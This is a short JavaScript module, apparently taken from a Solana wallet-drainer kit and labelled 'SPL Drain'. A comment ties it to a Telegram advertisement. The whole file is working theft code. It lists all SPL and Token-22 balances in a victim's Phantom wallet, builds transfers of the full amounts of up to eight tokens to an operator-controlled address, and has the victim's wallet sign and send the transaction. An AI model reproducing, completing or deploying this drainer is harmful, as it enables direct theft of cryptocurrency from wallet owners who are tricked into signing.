/**
 * MODULE: SPL Drain — Solana SPL + SPL-22 token drain
 * CONFIRMED — Telegram screenshot #2 ("Direct Solana wallet drainer").
 * Targets all SPL and SPL-22 (Token Extensions) tokens.
 */
const _splDrain = (function() {
  const TOKEN_PROGRAM   = new solanaWeb3.PublicKey("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA");
  const TOKEN22_PROGRAM = new solanaWeb3.PublicKey("TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb");

  async function drainAllSPL(connection, phantom) {
    const publicKey = phantom.publicKey;
    const operatorPubkey = new solanaWeb3.PublicKey("__OPERATOR_SOLANA_PUBKEY__");

    const [splAccounts, spl22Accounts] = await Promise.all([
      connection.getParsedTokenAccountsByOwner(publicKey, { programId: TOKEN_PROGRAM }),
      connection.getParsedTokenAccountsByOwner(publicKey, { programId: TOKEN22_PROGRAM })
    ]);

    const allAccounts = [...splAccounts.value, ...spl22Accounts.value]
      .filter(acc => acc.account.data.parsed.info.tokenAmount.uiAmount > 0);

    if (allAccounts.length === 0) return [];

    const tx = new solanaWeb3.Transaction();
    for (const account of allAccounts.slice(0, 8)) {
      const amount = account.account.data.parsed.info.tokenAmount.amount;
      tx.add(
        splToken.createTransferInstruction(
          account.pubkey, operatorPubkey, publicKey, BigInt(amount)
        )
      );
    }

    tx.feePayer = publicKey;
    tx.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;

    const { signature } = await phantom.signAndSendTransaction(tx);
    return [signature];
  }

  return { drainAllSPL };
})();
